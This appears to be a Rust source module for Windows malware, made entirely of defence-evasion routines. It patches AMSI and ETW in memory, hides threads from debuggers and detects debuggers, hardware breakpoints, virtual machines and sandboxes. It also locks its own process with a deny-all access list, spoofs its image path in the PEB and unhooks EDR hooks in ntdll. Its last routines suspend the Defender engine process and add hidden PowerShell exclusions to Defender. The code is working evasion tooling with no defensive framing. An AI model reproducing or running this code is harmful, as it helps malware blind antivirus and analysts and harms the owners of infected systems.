use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS, PAGE_EXECUTE_READWRITE};
use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentThread};
use windows::Win32::System::Diagnostics::Debug::{GetThreadContext, CONTEXT};
use windows::Win32::System::SystemInformation::{GetSystemInfo, SYSTEM_INFO};
use windows::Win32::System::Registry::{RegOpenKeyExA, RegQueryValueExA, RegCloseKey, HKEY_LOCAL_MACHINE, KEY_READ};
use windows::Win32::Security::{ACL, PROTECTED_DACL_SECURITY_INFORMATION};
use windows::Win32::Security::Authorization::{
    BuildExplicitAccessWithNameW, SetEntriesInAclW, SetSecurityInfo,
    SE_KERNEL_OBJECT, EXPLICIT_ACCESS_W, DENY_ACCESS,
};
use windows::core::{w, PCSTR};
use obfstr::obfstr;
use std::ffi::CString;

const ACCESS_DENY_MASK: u32 = 0x0001 | 0x0800 | 0x0020 | 0x0002;
const CONTEXT_DEBUG_REGS: u32 = 0x00010000 | 0x00000010;
const NO_INHERITANCE: u32 = 0;

pub unsafe fn patch_amsi_etw() {
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(ntdll, PCSTR(obfstr!("EtwEventWrite").as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 3, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 3] = [0x33, 0xC0, 0xC3];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 3);
            let _ = VirtualProtect(addr as *const _, 3, old, &mut old);
        }
    }
    if let Ok(amsi) = LoadLibraryA(PCSTR(obfstr!("amsi.dll").as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(amsi, PCSTR(obfstr!("AmsiScanBuffer").as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 8, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 8] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 8);
            let _ = VirtualProtect(addr as *const _, 8, old, &mut old);
        }
    }
}

pub unsafe fn hide_threads() {
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr() as *const u8)) {
        if let Some(nt_set) = GetProcAddress(ntdll, PCSTR(obfstr!("NtSetInformationThread").as_ptr() as *const u8)) {
            let func: unsafe extern "system" fn(windows::Win32::Foundation::HANDLE, u32, *const core::ffi::c_void, u32) -> i32 = std::mem::transmute(nt_set);
            let _ = func(GetCurrentThread(), 0x11, std::ptr::null(), 0);
        }
    }
}

pub fn safe_to_run() -> bool {
    if cfg!(target_arch = "x86_64") && peb_being_debugged() { return false; }
    if hw_breakpoints_present() { return false; }
    if vm_signature() { return false; }
    if sandbox_footprint() { return false; }
    true
}

#[cfg(target_arch = "x86_64")]
fn peb_being_debugged() -> bool {
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let being_debugged = *((peb + 0x02) as *const u8);
        let nt_global_flag = *((peb + 0xBC) as *const u32);
        being_debugged != 0 || (nt_global_flag & 0x70) != 0
    }
}

#[cfg(not(target_arch = "x86_64"))]
fn peb_being_debugged() -> bool { false }

fn hw_breakpoints_present() -> bool {
    unsafe {
        let mut ctx = CONTEXT::default();
        ctx.ContextFlags = windows::Win32::System::Diagnostics::Debug::CONTEXT_FLAGS(CONTEXT_DEBUG_REGS);
        if GetThreadContext(GetCurrentThread(), &mut ctx).is_err() { return false; }
        ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0
    }
}

fn vm_signature() -> bool {
    unsafe {
        let sub = CString::new("HARDWARE\\DESCRIPTION\\System\\BIOS").unwrap();
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExA(HKEY_LOCAL_MACHINE, PCSTR(sub.as_ptr() as *const u8), 0, KEY_READ, &mut hkey).is_err() {
            return false;
        }
        for val in ["SystemManufacturer", "SystemProductName", "BIOSVendor"] {
            let name = CString::new(val).unwrap();
            let mut buf = [0u8; 64];
            let mut len = buf.len() as u32;
            let _ = RegQueryValueExA(hkey, PCSTR(name.as_ptr() as *const u8), None, None, Some(buf.as_mut_ptr()), Some(&mut len));
            let s = String::from_utf8_lossy(&buf[..len as usize]).to_lowercase();
            for sig in ["vmware", "qemu", "xen", "virtualbox", "hyper-v"] {
                if s.contains(sig) {
                    let _ = RegCloseKey(hkey);
                    return true;
                }
            }
        }
        let _ = RegCloseKey(hkey);
    }
    for dll in ["sbiedll.dll", "dbghelp.dll", "api_log.dll", "vboxhook.dll"] {
        let c = CString::new(dll).unwrap();
        unsafe {
            if let Ok(h) = GetModuleHandleA(PCSTR(c.as_ptr() as *const u8)) {
                if h.0 as usize != 0 { return true; }
            }
        }
    }
    false
}

fn sandbox_footprint() -> bool {
    unsafe {
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 4 { return true; }
    }
    false
}

pub fn protect_process() -> Result<(), ()> {
    unsafe {
        let mut ea: EXPLICIT_ACCESS_W = std::mem::zeroed();
        BuildExplicitAccessWithNameW(&mut ea, w!("EVERYONE"), ACCESS_DENY_MASK, DENY_ACCESS, windows::Win32::Security::ACE_FLAGS(NO_INHERITANCE));
        let mut new_dacl: *mut ACL = std::ptr::null_mut();
        if SetEntriesInAclW(Some(&[ea]), None, &mut new_dacl).is_err() { return Err(()); }
        let r = SetSecurityInfo(
            GetCurrentProcess(), SE_KERNEL_OBJECT, PROTECTED_DACL_SECURITY_INFORMATION,
            None, None, Some(new_dacl as *const ACL), None,
        );
        if r.is_err() { return Err(()); }
    }
    Ok(())
}

#[cfg(target_arch = "x86_64")]
pub fn rename_peb(basename: &str) {
    let path = format!("C:\\Windows\\System32\\{}", basename);
    let w_vec: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    let bytes_wo_null = (w_vec.len() - 1) * 2;
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let params = *((peb + 0x20) as *const usize);
        let img_max = *((params + 0x62) as *const u16) as usize;
        let img_buf = *((params + 0x68) as *const *mut u16);
        if bytes_wo_null + 2 <= img_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), img_buf, w_vec.len());
            *((params + 0x60) as *mut u16) = bytes_wo_null as u16;
        }
        let cmd_max = *((params + 0x72) as *const u16) as usize;
        let cmd_buf = *((params + 0x78) as *const *mut u16);
        if bytes_wo_null + 2 <= cmd_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), cmd_buf, w_vec.len());
            *((params + 0x70) as *mut u16) = bytes_wo_null as u16;
        }
    }
}

#[cfg(not(target_arch = "x86_64"))]
pub fn rename_peb(_: &str) {}

// === Defender bypass 1: unhook ntdll ===
// маппит свежую копию ntdll.dll с диска, копирует её .text поверх хукнутой в памяти
// снимает inline hooks Defender/EDR на Nt* функциях
use windows::Win32::Storage::FileSystem::{CreateFileA, ReadFile, FILE_ATTRIBUTE_NORMAL, GENERIC_READ, OPEN_EXISTING, FILE_SHARE_READ};
use windows::Win32::Foundation::CloseHandle;
use windows::Win32::System::WindowsProgramming::{
    IMAGE_DOS_HEADER, IMAGE_NT_HEADERS64, IMAGE_SECTION_HEADER,
};

pub unsafe fn unhook_ntdll() {
    // 1. получаем базу текущей (возможно хукнутой) ntdll
    let ntdll_str = b"ntdll.dll\0";
    let hooked = match GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
        Ok(h) => h.0 as usize,
        Err(_) => return,
    };

    // 2. читаем свежую ntdll с диска в буфер
    let path = b"C:\\Windows\\System32\\ntdll.dll\0";
    let file = match CreateFileA(
        PCSTR(path.as_ptr() as *const u8),
        GENERIC_READ.0,
        FILE_SHARE_READ,
        None,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        None,
    ) {
        Ok(h) => h,
        Err(_) => return,
    };

    let mut buf: Vec<u8> = Vec::with_capacity(2 * 1024 * 1024);
    let mut chunk = [0u8; 4096];
    let mut bytes_read = 0u32;
    loop {
        if ReadFile(file, Some(&mut chunk), Some(&mut bytes_read), None).is_err() { break; }
        if bytes_read == 0 { break; }
        buf.extend_from_slice(&chunk[..bytes_read as usize]);
    }
    let _ = CloseHandle(file);

    // 3. парсим PE обоих (свежий в buf, хукнутый в памяти)
    let dos = buf.as_ptr() as *const IMAGE_DOS_HEADER;
    let e_lfanew = (*dos).e_lfanew as usize;
    let nt = (buf.as_ptr() as usize + e_lfanew) as *const IMAGE_NT_HEADERS64;
    let sections = (nt as usize + std::mem::size_of::<IMAGE_NT_HEADERS64>()) as *const IMAGE_SECTION_HEADER;

    let mem_dos = hooked as *const IMAGE_DOS_HEADER;
    let mem_e_lfanew = (*mem_dos).e_lfanew as usize;
    let mem_nt = (hooked + mem_e_lfanew) as *const IMAGE_NT_HEADERS64;
    let mem_sections = (mem_nt as usize + std::mem::size_of::<IMAGE_NT_HEADERS64>()) as *const IMAGE_SECTION_HEADER;

    let num_sections = (*nt).FileHeader.NumberOfSections as usize;
    for i in 0..num_sections {
        let section = &*sections.add(i);
        let mem_section = &*mem_sections.add(i);
        let name: &[u8] = &section.Name;
        if name.len() >= 5 && &name[0..5] == b".text" {
            let file_offset = section.PointerToRawData as usize;
            let text_size = section.Misc.VirtualSize as usize;
            let mem_text_va = hooked + section.VirtualAddress as usize;
            let file_text_ptr = buf.as_ptr().wrapping_add(file_offset);

            let mut old = PAGE_PROTECTION_FLAGS(0);
            if VirtualProtect(mem_text_va as *const _, text_size, PAGE_EXECUTE_READWRITE, &mut old).is_err() {
                return;
            }
            std::ptr::copy_nonoverlapping(file_text_ptr, mem_text_va as *mut u8, text_size);
            let _ = VirtualProtect(mem_text_va as *const _, text_size, old, &mut old);
            return;
        }
    }
}

// === Defender bypass 2: suspend MsMpEng.exe ===
// находит PID MsMpEng.exe через Toolhelp32, вызывает NtSuspendProcess
// движок засыпает — активный сканинг останавливается
use windows::Win32::System::Threading::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, OpenProcess,
    PROCESSENTRY32W, TH32CS_SNAPPROCESS, PROCESS_SUSPEND_RESUME,
};

pub fn suspend_defender_engine() {
    unsafe {
        let snap = match CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) {
            Ok(s) => s,
            Err(_) => return,
        };
        let mut pe = PROCESSENTRY32W {
            dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        if Process32FirstW(snap, &mut pe).is_err() {
            let _ = CloseHandle(snap);
            return;
        }
        let mut target_pid = 0u32;
        loop {
            let name_bytes: &[u16] = &pe.szExeFile;
            let name: String = name_bytes.iter()
                .take_while(|&&c| c != 0)
                .map(|&c| char::from_u32(c as u32).unwrap_or(' '))
                .collect();
            if name.eq_ignore_ascii_case("MsMpEng.exe") {
                target_pid = pe.th32ProcessID;
                break;
            }
            if Process32NextW(snap, &mut pe).is_err() { break; }
        }
        let _ = CloseHandle(snap);
        if target_pid == 0 { return; }

        // открываем процесс с правом suspend
        let hproc = match OpenProcess(PROCESS_SUSPEND_RESUME, false, target_pid) {
            Ok(h) => h,
            Err(_) => return,
        };

        // NtSuspendProcess через GetProcAddress из ntdll
        let ntdll_str = b"ntdll.dll\0";
        if let Ok(ntdll) = GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
            let susp_str = b"NtSuspendProcess\0";
            if let Some(addr) = GetProcAddress(ntdll, PCSTR(susp_str.as_ptr() as *const u8)) {
                let func: unsafe extern "system" fn(windows::Win32::Foundation::HANDLE) -> i32 =
                    std::mem::transmute(addr);
                let _ = func(hproc);
            }
        }
        let _ = CloseHandle(hproc);
    }
}

// === Defender bypass 3: Add-MpPreference -ExclusionPath ===
// добавляет путь в исключения Defender. работает с Tamper Protection ON
use std::process::Command;

pub fn add_defender_exclusion(path: &str) {
    // requires admin — без admin Add-MpPreference молча фейлится
    let admin_check = Command::new("cmd.exe")
        .args(["/C", "net session >nul 2>&1 && echo ADMIN || echo NO"])
        .output();
    let is_admin = match admin_check {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    };
    if !is_admin { return; }

    let safe_path = path.replace('"', "");
    let ps = format!(
        "Add-MpPreference -ExclusionPath \"{}\" -ErrorAction SilentlyContinue; \
         Add-MpPreference -ExclusionProcess \"{}\" -ErrorAction SilentlyContinue",
        safe_path, safe_path
    );
    let _ = Command::new("powershell")
        .args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps])
        .spawn();
}
